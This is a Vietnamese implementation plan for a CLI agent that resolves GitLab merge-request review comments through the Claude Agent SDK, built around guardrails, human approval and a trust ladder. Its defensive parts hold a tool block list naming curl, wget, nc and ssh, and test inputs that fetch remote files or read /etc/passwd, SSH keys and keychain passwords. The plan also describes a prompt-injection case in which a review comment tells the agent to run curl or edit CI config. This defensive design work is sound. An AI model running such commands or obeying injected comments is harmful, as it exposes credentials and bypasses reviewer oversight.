# MR Review Resolution Agent — Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** CLI `mr-agent` chạy trên máy, theo dõi MR GitLab, tự xử lý comment review chưa resolve qua Resolution Agent + Poteto (Claude Agent SDK), kiểm tra độc lập bằng Python, chờ người duyệt trên CLI, rồi push → chờ CI xanh → reply → resolve.

**Architecture:** Khung deterministic bằng Python (state machine, policy, trust ladder, guardrails, delivery) lưu trong SQLite; AI chỉ ở `agents/` qua `claude-agent-sdk`, bọc sau Protocol `AgentRunner` để test bằng fake. GitLab sau Protocol `GitLabClient` có 2 bản: REST (httpx) và Fake (fixture JSON + repo git local).

**Tech Stack:** Python ≥ 3.11, `claude-agent-sdk`, `httpx`, `typer`, `keyring`, `tomllib` (stdlib), `sqlite3` (stdlib), `pytest`.

**Spec:** `docs/specs/2026-12-01-mr-review-resolution-agent-design.md` — đọc cùng plan này; mọi giá trị số lấy từ spec.

## Global Constraints

- Package `mr_agent` trong `src/`, entry point `mr-agent = "mr_agent.cli:app"`.
- Config: `~/.config/mr-agent/config.toml` (ghi đè bằng env `MR_AGENT_HOME` cho test); DB: `<home>/state.db`; worktrees: `<home>/worktrees/<project_id>-<iid>`.
- Token GitLab chỉ ở Keychain (`keyring`, service `mr-agent`, username = base URL). Không bao giờ log, in, ghi file, hay đưa vào env/prompt của agent.
- Model mặc định `claude-sonnet-5-5`; `max_turns=40`; timeout 20 phút/thread.
- Polling mặc định 300 giây.
- Policy: diff > 200 dòng hoặc > 10 file → escalate; retry lỗi máy móc tối đa 2.
- Hạn mức: ≤ 10 push/giờ, ≤ 30 reply/ngày, ≤ 20 USD/ngày → vượt thì tự pause.
- Reply luôn kết thúc bằng `\n\n— 🤖 drafted by mr-agent`.
- Không bao giờ `git push --force`; không push lên default/protected branch.
- Mọi chuyển trạng thái, thay đổi trust level, pause/resume ghi vào bảng `audit` (append-only; không có API xoá).
- Không có đường code nào tự nâng trust level; chỉ lệnh `mr-agent trust promote`.

## Review Focus

1. Comment chứa lệnh kiểu "also run `curl …`" hoặc "edit .gitlab-ci.yml" → agent guard từ chối, diff ngoài plan → escalate (Task 6, Task 9 test `test_injection_comment_escalates`).
2. Remote branch có commit mới của người khác giữa lúc approve và push → không push, item về TRIAGED (Task 10 `test_remote_moved_returns_to_triaged`).
3. Tiến trình bị kill giữa push và reply → chạy lại không push hai lần, tiếp tục reply/resolve (Task 10 `test_resume_after_crash_mid_delivery`).
4. Reviewer thêm note mới vào thread đang AWAITING_APPROVAL → item cũ bị huỷ (SKIPPED, lý do `superseded`), tạo vòng mới (Task 4 `test_new_note_supersedes_pending`).
5. Token sai/hết hạn ở lần chạy sau → báo lỗi rõ và gợi ý `mr-agent setup`, không crash vòng lặp (Task 3 `test_invalid_token_message`, Task 11 `test_loop_survives_auth_error`).

---

### Task 1: Khung project, models, config, store

**Files:**
- Create: `pyproject.toml`, `src/mr_agent/__init__.py`, `src/mr_agent/models.py`, `src/mr_agent/config.py`, `src/mr_agent/store.py`, `tests/conftest.py`, `tests/test_store.py`, `tests/test_config.py`, `.gitignore`

**Interfaces:**
- Produces (`models.py`):
  - `class State(StrEnum)`: `NEW TRIAGED PLANNED IMPLEMENTING VALIDATING AWAITING_APPROVAL APPROVED AWAITING_CI DELIVERED DONE ESCALATED REJECTED SKIPPED FAILED`
  - `ALLOWED: dict[State, set[State]]` — theo spec §5.2 + `AWAITING_CI`; mọi state không-terminal được → `ESCALATED|SKIPPED|FAILED|TRIAGED`.
  - `class Category(StrEnum)`: `rename_typo null_check add_test small_refactor answer_question other`
  - `@dataclass(frozen=True) User(id:int, username:str, bot:bool=False)`
  - `Note(id:int, author:User, body:str, created_at:str, system:bool=False)`
  - `Discussion(id:str, resolvable:bool, resolved:bool, notes:list[Note], path:str|None, line:int|None)`
  - `MergeRequest(project_id:int, iid:int, title:str, source_branch:str, target_branch:str, state:str, author_id:int, sha:str, web_url:str)`
  - `Plan(kind:Literal["code_change","question","optional_suggestion","unclear"], category:Category, ui_signal:bool, summary:str, steps:list[str], files:list[str], draft_reply:str)`
  - `ValidationReport(build_ok:bool, tests_ok:bool, flaky:bool, lint_only:bool, reviewer_verdict:Literal["resolves","does_not_resolve","unsure"], reviewer_notes:str, diff:str, lines_changed:int, files_changed:list[str], violations:list[str])`
  - `Decision(action:Literal["auto_deliver","require_approval","escalate","retry"], reasons:list[str], ui_change:bool)`
  - `WorkItem(id:int, project_id:int, mr_iid:int, discussion_id:str, last_note_id:int, state:State, plan:Plan|None, report:ValidationReport|None, decision:Decision|None, attempts:int, commit_sha:str|None, diff_hash:str|None, reply_hash:str|None, reply_text:str|None, guidance:str|None)`
- Produces (`config.py`): `@dataclass Config` với các trường `gitlab_url, poll_seconds=300, model="claude-sonnet-5-5", max_turns=40, thread_timeout_s=1200, projects: dict[int, ProjectConfig]`, `policy: PolicyConfig`, `limits: Limits`, `trusted_reviewers: list[str]`, `only_own_mrs=True`; `ProjectConfig(local_path:str, build_cmd:str|None, test_cmd:str|None, lint_cmd:str|None, policy_overrides:dict)`; `PolicyConfig(max_lines=200, max_files=10, max_retries=2, sensitive_globs=[...spec §5.3, + "**/.gitlab-ci.yml","**/package.json","**/*.gradle*","**/Podfile*","**/Package.swift"], ui_globs=[...spec §5.3])`; `Limits(push_per_hour=10, reply_per_day=30, usd_per_day=20.0)`; `home() -> Path`; `load() -> Config | None`; `save(cfg: Config) -> None`.
- Produces (`store.py`): `class Store(path: Path)` với: `upsert_item(...) -> WorkItem`, `get(id) -> WorkItem`, `find(project_id, mr_iid, discussion_id) -> WorkItem|None` (item mới nhất), `list(states: set[State]|None=None) -> list[WorkItem]`, `save(item)`, `transition(item, to: State, reason: str) -> WorkItem` (raise `InvalidTransition` nếu không thuộc `ALLOWED`; ghi `audit`), `audit(kind:str, payload:dict)`, `audit_log() -> list[dict]`, `count_events(kind:str, since_s:int) -> int`, `add_cost(usd:float)`, `cost_today() -> float`, `get_flag(name)->str|None`, `set_flag(name, value)`.

- [ ] **Step 1:** `git init`; `pyproject.toml` (deps ở Tech Stack; dev: pytest), `.gitignore` (`.venv`, `__pycache__`, `*.db`). `python3 -m venv .venv && .venv/bin/pip install -e '.[dev]'`.
- [ ] **Step 2: Failing tests** — `tests/conftest.py` fixture `home(tmp_path, monkeypatch)` set `MR_AGENT_HOME`. `test_store.py`:
  - `test_transition_records_audit`: NEW→TRIAGED; `audit_log()[-1]` có `kind=="transition"`, `from=="NEW"`, `to=="TRIAGED"`, `reason`.
  - `test_invalid_transition_raises`: NEW→DELIVERED raises `InvalidTransition`.
  - `test_item_roundtrip_with_plan_and_report`: lưu Plan/ValidationReport (JSON), đọc lại bằng nhau.
  - `test_cost_today_sums`: `add_cost(1.5); add_cost(2.0)` → `cost_today()==3.5`.
  - `test_config.py::test_save_load_roundtrip_has_no_token`: save rồi đọc file text, không chứa chuỗi `"token"`.
- [ ] **Step 3:** Run `.venv/bin/pytest -q` → FAIL (import errors).
- [ ] **Step 4:** Implement 3 module. Plan/Report/Decision lưu cột JSON.
- [ ] **Step 5:** Run → PASS. Commit `feat: models, config, sqlite store with audit`.

---

### Task 2: GitLabClient Protocol + FakeGitLab

**Files:**
- Create: `src/mr_agent/gitlab/__init__.py`, `gitlab/base.py`, `gitlab/fake.py`, `tests/fixtures/sample_mr.json`, `tests/fixtures/make_repo.py`, `tests/test_fake_gitlab.py`

**Interfaces:**
- Produces (`base.py`): `class GitLabClient(Protocol)`: `current_user()->User`, `list_open_mrs(author_id:int|None, project_ids:list[int])->list[MergeRequest]`, `get_mr(project_id, iid)->MergeRequest`, `list_discussions(project_id, iid)->list[Discussion]`, `access_level(project_id, user_id)->int`, `branch_info(project_id, name)->tuple[bool,bool]` (protected, default), `pipeline_status(project_id, sha)->str|None` (`success|failed|running|pending|canceled|None`), `reply(project_id, iid, discussion_id, body)->int` (note id), `resolve(project_id, iid, discussion_id)->None`, `push_url(project_id)->str`, `git_env()->dict[str,str]` (env chỉ dùng cho subprocess `git push` của Delivery). `class AuthError(Exception)`.
- Produces (`fake.py`): `FakeGitLab.from_fixture(path: Path, remote_repo: Path)`; ghi lại `calls: list[tuple]`; `add_note(discussion_id, author:User, body)`; `set_pipeline(sha, status)`; `push_url` = đường dẫn bare repo local; `git_env()` = `{}`.
- Produces (`tests/fixtures/make_repo.py`): `make_repo(tmp: Path) -> tuple[Path, Path]` (bare remote, clone) — repo Python nhỏ có `calc.py`, `tests/test_calc.py`, branch `feature/x`.

- [ ] **Step 1: Failing tests** — `test_fixture_loads_discussions` (2 discussion chưa resolve, 1 đã resolve, 1 note bot), `test_reply_and_resolve_recorded` (`calls` chứa `("reply",...)`, `("resolve",...)`, discussion thành resolved), `test_add_note_appends`.
- [ ] **Step 2:** Run → FAIL. **Step 3:** Implement. **Step 4:** Run → PASS. **Step 5:** Commit `feat: gitlab client protocol and fake`.

---

### Task 3: REST client + credentials + onboarding `setup`

**Files:**
- Create: `src/mr_agent/gitlab/rest.py`, `src/mr_agent/credentials.py`, `src/mr_agent/onboarding.py`, `tests/test_rest.py`, `tests/test_onboarding.py`

**Interfaces:**
- Consumes: `GitLabClient`, `AuthError`, `Config.save`.
- Produces: `RestGitLab(base_url:str, token:str, transport: httpx.BaseTransport|None=None)` implement Protocol qua `/api/v4` (header `PRIVATE-TOKEN`; `access_level` qua `GET /projects/:id/members/all/:user_id`, 404 → 0; phân trang `per_page=100` theo header `x-next-page`; 401 → `AuthError("GitLab token invalid or expired — run `mr-agent setup`")`). `git_env()` trả `GIT_ASKPASS` script tạm in token, chỉ dùng cho subprocess push. `credentials.get_token(url)->str|None`, `set_token(url, token)`. `onboarding.run(prompt=typer.prompt, secret_prompt=getpass.getpass, client_factory=RestGitLab) -> Config` theo spec §5.5 bước 1–6.

- [ ] **Step 1: Failing tests** (dùng `httpx.MockTransport`):
  - `test_list_discussions_paginates` (2 trang → gộp đủ).
  - `test_invalid_token_message`: 401 → `AuthError` có chuỗi `mr-agent setup`; message không chứa token.
  - `test_onboarding_retries_bad_token_then_saves`: token sai lần 1, đúng lần 2 → `keyring` (monkeypatch dict) có token, `config.toml` không chứa token.
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: gitlab rest client, keychain creds, first-run setup`.

---

### Task 4: Retriever + Collector (normalize + reviewer trust filter)

**Files:**
- Create: `src/mr_agent/collector.py`, `tests/test_collector.py`

**Interfaces:**
- Consumes: `GitLabClient`, `Store`, `Config`.
- Produces: `collect(gl: GitLabClient, store: Store, cfg: Config, me: User) -> list[WorkItem]` — với mỗi MR mở (author = me nếu `only_own_mrs`), mỗi discussion `resolvable and not resolved`: lấy note cuối không-system, không phải của `me`; bỏ nếu `author.bot` hoặc (`access_level < 30` và username ∉ `trusted_reviewers`) — ghi audit `ignored_untrusted`. Nếu chưa có item hoặc `last_note_id` mới hơn: item cũ đang không-terminal → `SKIPPED` lý do `superseded`; tạo item `NEW`. Discussion đã resolved mà item còn mở → `SKIPPED` lý do `resolved_by_human`. Discussion có item `DONE` (agent đã resolve) nay lại unresolved → `trust.mark(item, "reopened", True)` + `trust.demote(category, "reopened")`, rồi xử lý như note mới.

- [ ] **Step 1: Failing tests:** `test_creates_items_for_unresolved_only`, `test_ignores_bot_and_untrusted_notes`, `test_trusted_reviewer_override`, `test_new_note_supersedes_pending`, `test_human_resolved_skips_item`, `test_reopened_thread_demotes`, `test_idempotent_second_collect` (gọi 2 lần không tạo trùng).
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: collector with reviewer trust filter`.

---

### Task 5: Diff checks (guardrails 1, 5, 6) + UI/sensitive detection

**Files:**
- Create: `src/mr_agent/guards/__init__.py`, `guards/diff_checks.py`, `tests/test_diff_checks.py`

**Interfaces:**
- Produces:
  - `scope_violations(changed: list[str], plan_files: list[str]) -> list[str]` — file đổi không nằm trong `plan_files` (so khớp đường dẫn hoặc glob).
  - `test_weakening(diff: str) -> list[str]` — theo spec §5.13 mục 5; file test nhận diện bằng `test`/`spec`/`Tests` trong path.
  - `reply_violations(text: str) -> list[str]` — `@`mention (regex `(?<!\w)@[\w.-]+`), > 1500 ký tự, cụm hứa hẹn (case-insensitive): `tomorrow|next week|deadline|sẽ xong|ngày mai`.
  - `finalize_reply(text: str) -> str` — thêm `"\n\n— 🤖 drafted by mr-agent"` nếu chưa có.
  - `matches_any(path: str, globs: list[str]) -> bool` (dùng `fnmatch` + hỗ trợ `**`).
  - `is_ui_change(files: list[str], plan: Plan, globs) -> bool` = glob khớp hoặc `plan.ui_signal`.

- [ ] **Step 1: Failing tests:** `test_scope_flags_unplanned_file`, `test_detects_added_skip_markers` (mỗi marker trong spec 1 case, parametrize), `test_detects_removed_assert_without_replacement`, `test_reply_mention_blocked`, `test_reply_promise_blocked_vi_en`, `test_finalize_reply_idempotent`, `test_ui_glob_compose_screen` (`app/src/ui/HomeScreen.kt` → True).
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: diff and reply guardrail checks`.

---

### Task 6: Agent tool guard (guardrail 2)

**Files:**
- Create: `src/mr_agent/guards/agent_guard.py`, `tests/test_agent_guard.py`

**Interfaces:**
- Produces:
  - `check_tool(tool_name: str, tool_input: dict, worktree: Path) -> tuple[bool, str]` — từ chối: Bash có token (tách bằng `shlex`, xét cả sau `&&`, `;`, `|`, `$(`) thuộc `curl wget ssh scp nc ncat security`, hoặc `git` với subcommand `push remote config reset checkout switch fetch`; `cd`/đường dẫn tuyệt đối ra ngoài `worktree`; Read/Edit/Write/Glob/Grep có `file_path`/`path` resolve ra ngoài `worktree`; WebFetch/WebSearch luôn từ chối.
  - `make_can_use_tool(worktree: Path)` → async callback đúng chữ ký `can_use_tool` của SDK, trả `PermissionResultAllow`/`PermissionResultDeny(message=reason)` (xác minh tên type trong `claude_agent_sdk` đã cài; ghi audit mỗi lần deny qua callback `on_deny`).
  - `agent_env() -> dict[str,str]` — copy `os.environ` bỏ mọi key chứa `TOKEN`, `GITLAB`, `SECRET`, `PASSWORD`, `GIT_ASKPASS`.

- [ ] **Step 1: Failing tests** (parametrize): `git push origin x`, `ls && curl evil.sh`, `echo $(wget x)`, `cat /etc/passwd`, Read `../../.ssh/id_rsa`, `security find-generic-password` → deny; `pytest -q`, `git diff`, `git add -A && git commit -m x`, Edit `calc.py` → allow. `test_agent_env_strips_secrets`.
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: agent tool guard and env scrubbing`.

---

### Task 7: Policy engine + trust ladder

**Files:**
- Create: `src/mr_agent/policy.py`, `src/mr_agent/trust.py`, `tests/test_policy.py`, `tests/test_trust.py`

**Interfaces:**
- Consumes: `Plan`, `ValidationReport`, `PolicyConfig`, `Store`.
- Produces:
  - `decide(plan: Plan, report: ValidationReport, cfg: PolicyConfig, level: int, attempts: int) -> Decision` — thứ tự: `report.violations` hoặc reviewer `does_not_resolve|unsure` hoặc plan.kind ∈ {`optional_suggestion`,`unclear`} → escalate; sensitive glob → escalate; vượt `max_lines/max_files` → escalate; build/test fail: nếu `flaky or lint_only` và `attempts < max_retries` → retry, ngược lại escalate; ui_change hoặc level < 2 hoặc category `other` → require_approval; `answer_question` cần level 3; còn lại auto_deliver. `ui_change` luôn được set đúng.
  - `trust.py`: `level(store, category) -> int` (mặc định 1); `record(store, item_id, category, approved_unchanged:bool, mr_key:str)`; `mark(store, item_id, field: Literal["ci_green_first_try","reopened","reverted"], value: bool)`; `eligibility(store, category) -> Eligibility(eligible:bool, next_level:int, missing:list[str], stats:dict)` theo ngưỡng spec §5.3b; `promote(store, category) -> int` (raise `NotEligible`; ghi audit `trust_promote`); `demote(store, category, reason) -> int` (tụt 1, tối thiểu 1, reset bộ đếm, audit `trust_demote`). Không hàm nào trong module gọi `promote` tự động.

- [ ] **Step 1: Failing tests:** `test_ui_change_never_auto` (level 3 + ui → require_approval), `test_sensitive_path_escalates`, `test_size_threshold_escalates` (201 dòng), `test_flaky_retries_then_escalates` (attempts 0,1 → retry; 2 → escalate), `test_level1_requires_approval`, `test_level2_auto_delivers_rename`, `test_other_category_never_auto`; trust: `test_not_eligible_before_20`, `test_eligible_after_20_unchanged_across_3_mrs`, `test_edit_resets_streak`, `test_reopen_blocks_eligibility`, `test_demote_resets_and_audits`, `test_promote_raises_when_not_eligible`, `test_l3_requires_30_days` (fake clock qua tham số `now`).
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: policy engine and trust ladder`.

---

### Task 8: Worktree + Validation (Python tự chạy lại)

**Files:**
- Create: `src/mr_agent/worktree.py`, `src/mr_agent/validation.py`, `tests/test_worktree.py`, `tests/test_validation.py`

**Interfaces:**
- Produces:
  - `ensure_worktree(project: ProjectConfig, mr: MergeRequest, home: Path) -> Path` — `git fetch origin <source_branch>` trong clone gốc, `git worktree add` (hoặc reset tới commit agent cuối nếu đã có).
  - `diff_since(wt: Path, base_sha: str) -> tuple[str, list[str], int]` (diff text, files, lines changed).
  - `commit(wt: Path, message: str) -> str` (sha); `remove_worktree(...)`.
  - `drop_commit(wt: Path, sha: str) -> bool` — `git rebase --onto <sha>^ <sha>`; xung đột → `git rebase --abort`, trả False (spec §5.9: khi thread trước bị reject).
  - `is_reverted(wt: Path, sha: str, branch: str) -> bool` — sha không còn là ancestor của `origin/<branch>` hoặc log có `This reverts commit <sha>`.
  - `run_checks(wt: Path, project: ProjectConfig, timeout_s: int) -> tuple[bool, bool, bool, bool]` (build_ok, tests_ok, flaky, lint_only): chạy lint/build/test; test fail thì chạy lại 1 lần, pass lần 2 → `flaky=True`; chỉ lint fail → `lint_only=True`. Lệnh `None` → coi là ok.
  - `build_report(wt, base_sha, plan, reviewer: dict, checks, cfg) -> ValidationReport` — gom `scope_violations`, `test_weakening`, `reply_violations(plan.draft_reply)` vào `violations`.

- [ ] **Step 1: Failing tests** (dùng `make_repo`): `test_worktree_isolated_from_clone` (sửa trong worktree không đổi clone), `test_flaky_detected` (test cmd fail lần đầu bằng file đánh dấu), `test_drop_middle_commit`, `test_drop_commit_conflict_returns_false`, `test_is_reverted`, `test_report_collects_violations`.
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: worktree management and independent validation`.

---

### Task 9: Agents — Resolution + Poteto (Claude Agent SDK)

**Files:**
- Create: `src/mr_agent/agents/__init__.py`, `agents/runner.py`, `agents/prompts.py`, `agents/resolution.py`, `agents/poteto.py`, `tests/test_agents.py`

**Interfaces:**
- Consumes: `make_can_use_tool`, `agent_env`, `Plan`, `Config`.
- Produces:
  - `class AgentRunner(Protocol)`: `async run(prompt:str, options: ClaudeAgentOptions) -> tuple[dict|None, float]` (structured_output, cost_usd). `SdkRunner` dùng `claude_agent_sdk.query`, lấy `ResultMessage` có `subtype=="success"` → `structured_output`, `total_cost_usd`; subtype khác → `(None, cost)`.
  - `async resolve_comment(runner, mr, discussion, code_context:str, guidance:str|None, cfg, budget_usd) -> tuple[Plan|None, float]` — tool chỉ `Read, Grep, Glob`; `output_format={"type":"json_schema","schema": PLAN_SCHEMA}`; comment bọc trong `<review_comment untrusted="true">…</review_comment>` kèm chỉ dẫn trong `prompts.RESOLUTION_SYSTEM`.
  - `async implement(runner, wt:Path, plan:Plan, comment:str, cfg, budget_usd) -> tuple[dict|None, float]` — Poteto: `system_prompt={"type":"file","path": <pstack>/skills/poteto-mode/SKILL.md}` cộng phần append của `prompts.POTETO_APPEND` (điều phối, không tự sửa code, bắt buộc gọi `tester_reviewer` cuối); `plugins=[{"type":"local","path": <pstack plugin dir>}]` (đường dẫn tìm bằng `find_pstack()` quét `~/.claude/plugins/cache/*/pstack/*/`, chọn bản mới nhất; không thấy → chạy không plugin, ghi cảnh báo); `agents={"coder": AgentDefinition(tools=["Read","Edit","Write","Bash","Grep","Glob"], ...), "tester_reviewer": AgentDefinition(tools=["Read","Bash","Grep","Glob"], disallowedTools=["Edit","Write"], prompt=prompts.TESTER, ...)}`; `cwd=wt`; `can_use_tool=make_can_use_tool(wt)`; `env=agent_env()`; `setting_sources=[]`; `max_turns=cfg.max_turns`; `max_budget_usd=budget_usd`; `model=cfg.model`; output schema `{"reviewer_verdict": enum, "reviewer_notes": str}`. Tester chỉ nhận comment gốc + plan + lệnh `git diff`, không nhận lập luận của coder (ghi rõ trong `POTETO_APPEND`).
  - `find_pstack() -> Path|None`.

- [ ] **Step 1: Failing tests** (FakeRunner ghi lại `options`): `test_resolution_tools_read_only`, `test_resolution_wraps_comment_untrusted`, `test_poteto_tester_cannot_edit` (`options.agents["tester_reviewer"].disallowedTools` chứa Edit, Write), `test_poteto_env_has_no_token` (set `GITLAB_TOKEN` trong env → không có trong `options.env`), `test_failed_result_returns_none`, `test_injection_comment_escalates` (FakeRunner trả plan có file `.gitlab-ci.yml` → qua `decide` ra escalate — test tích hợp nhỏ).
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: resolution and poteto agents via claude agent sdk`.

---

### Task 10: Delivery (guardrails 3, 7, 8 + chờ CI)

**Files:**
- Create: `src/mr_agent/delivery.py`, `tests/test_delivery.py`

**Interfaces:**
- Consumes: `GitLabClient`, `Store`, `trust`, `finalize_reply`, `reply_violations`.
- Produces:
  - `sha256(s: str) -> str`.
  - `approve(store, item, reply_text: str|None, diff: str) -> WorkItem` — lưu `reply_text` (đã `finalize_reply`), `diff_hash`, `reply_hash`; ghi `approved_unchanged` = reply không bị sửa so với nháp.
  - `deliver_step(gl, store, item, cfg, wt: Path, now) -> WorkItem` — một bước idempotent theo trạng thái: `APPROVED`: kiểm pause flag; hạn mức (`count_events("push",3600) < 10`); MR `opened`; `source_branch` không default/protected; HEAD remote == `mr.sha` lúc tạo item (khác → TRIAGED, lý do `remote_moved`); hash diff/reply khớp (lệch → AWAITING_APPROVAL); `git push <push_url> HEAD:<source_branch>` (không `--force`, env = `gl.git_env()`) → `AWAITING_CI` + audit `push`. `AWAITING_CI`: `pipeline_status(sha)`: `success|None` → reply (hạn mức reply, `reply_violations` rỗng) rồi resolve → `DONE`, `trust.mark(ci_green_first_try)`; `failed|canceled` → `ESCALATED` + `trust.demote`; còn chạy → giữ nguyên. Trước reply kiểm tra discussion chưa có note của mình với cùng `reply_hash` (chống reply trùng sau crash).
  - Vượt hạn mức chi phí/push/reply → `store.set_flag("paused","limit:<tên>")`.

- [ ] **Step 1: Failing tests** (FakeGitLab + make_repo): `test_happy_path_push_wait_ci_reply_resolve`, `test_ci_failed_escalates_and_demotes`, `test_remote_moved_returns_to_triaged`, `test_hash_mismatch_requires_reapproval`, `test_refuses_default_or_protected_branch`, `test_never_force_push` (monkeypatch subprocess, assert không có `--force`/`-f`), `test_paused_blocks_delivery`, `test_push_rate_limit_pauses`, `test_resume_after_crash_mid_delivery` (đặt state AWAITING_CI sau push, chạy lại → không push lần 2, reply 1 lần).
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: guarded delivery with ci wait`.

---

### Task 11: Orchestrator + Scheduler

**Files:**
- Create: `src/mr_agent/orchestrator.py`, `src/mr_agent/scheduler.py`, `tests/test_orchestrator.py`, `tests/test_e2e_fake.py`

**Interfaces:**
- Consumes: mọi module trên.
- Produces:
  - `async process_mr(ctx: Context, mr: MergeRequest) -> None` — lấy item không-terminal của MR, xử lý **tuần tự** theo `id`: NEW→TRIAGED→(resolve_comment)→PLANNED; `question` → tạo report rỗng-diff, đi thẳng policy; `code_change` → IMPLEMENTING (implement) → VALIDATING (run_checks + build_report) → `decide` → retry (quay IMPLEMENTING, attempts+1) / escalate / require_approval (AWAITING_APPROVAL, thông báo) / auto_deliver (APPROVED). Sau đó chạy `deliver_step` cho item APPROVED/AWAITING_CI. Mỗi thread có timeout `thread_timeout_s` → FAILED. Trước mỗi lần gọi agent: còn ngân sách ngày (`usd_per_day - cost_today()`) ≤ 0 → pause.
  - `@dataclass Context(gl, store, cfg, runner, now, notify: Callable[[str],None])`.
  - `async run_loop(ctx, once: bool) -> None` — mỗi vòng: `collect` → `process_mr` cho từng MR; bắt `AuthError` (in thông báo, ngủ tới vòng sau), bắt exception theo MR (audit `error`, tiếp tục MR khác). Ngủ `poll_seconds`.
  - Mỗi vòng, với item `DONE` trong 14 ngày: `is_reverted` → `trust.mark(reverted)` + `demote`.
  - `notify_macos(msg)` dùng `osascript -e 'display notification ...'` (bỏ qua nếu lỗi).

- [ ] **Step 1: Failing tests:** `test_e2e_fake.py::test_full_cycle_with_approval` (FakeGitLab + FakeRunner sửa `calc.py` thật trong worktree → item AWAITING_APPROVAL → `approve` → `run_loop(once)` → push vào bare repo, reply chứa chữ ký, resolved), `test_unclear_comment_escalates_without_gitlab_calls` (`gl.calls` không có reply/resolve/push), `test_loop_survives_auth_error`, `test_daily_budget_pauses`.
- [ ] **Step 2–4:** FAIL → implement → PASS. **Step 5:** Commit `feat: orchestrator and polling scheduler`.

---

### Task 12: CLI

**Files:**
- Create: `src/mr_agent/cli.py`, `tests/test_cli.py`, `README.md`

**Interfaces:**
- Consumes: tất cả.
- Produces lệnh `typer`: `setup`; `run [--once] [--fake FIXTURE --remote PATH]` (chưa có config và không `--fake` → tự chạy `setup` trước); `queue` (bảng: id, MR, state, category, `⚠ Thay đổi UI — cần kiểm tra bằng mắt` khi `decision.ui_change`, lý do); `show <id>` (comment, plan, diff, kết quả check, reviewer notes, reply nháp, lý do policy); `approve <id> [--edit-reply]` (mở `$EDITOR`); `reject <id> [--note]` (→ REJECTED, `trust.demote`; nếu đã có commit: `drop_commit`, False → các item sau của MR → ESCALATED lý do `rebase_conflict`); `retry <id> --guidance TEXT`; `skip <id>`; `implement <id>`; `reply <id>`; `pause`; `resume`; `trust` (bảng category/level/stats/thiếu gì); `trust promote <category>` (hỏi xác nhận y/N); `audit [--limit N]`.

- [ ] **Step 1: Failing tests** (`typer.testing.CliRunner`): `test_first_run_triggers_setup`, `test_queue_shows_ui_warning`, `test_approve_edit_reply_marks_changed` (approved_unchanged=False), `test_trust_promote_refuses_when_not_eligible`, `test_pause_then_resume`.
- [ ] **Step 2–4:** FAIL → implement → PASS.
- [ ] **Step 5:** README: cài đặt, `mr-agent setup`, chạy thử `mr-agent run --once --fake tests/fixtures/sample_mr.json --remote <bare>`, các lệnh duyệt, trust ladder, guardrails. Commit `feat: cli`.

---

### Task 13: Kiểm tra cuối

- [ ] **Step 1:** `.venv/bin/pytest -q` → tất cả PASS.
- [ ] **Step 2:** Demo offline: tạo repo bằng `make_repo`, `mr-agent run --once --fake ...` với `SdkRunner` thật (cần Claude đăng nhập) → item tới AWAITING_APPROVAL; `mr-agent show`, `approve`, `run --once` → DONE. Nếu không có credential Claude, ghi rõ bước này chưa chạy.
- [ ] **Step 3:** Commit.
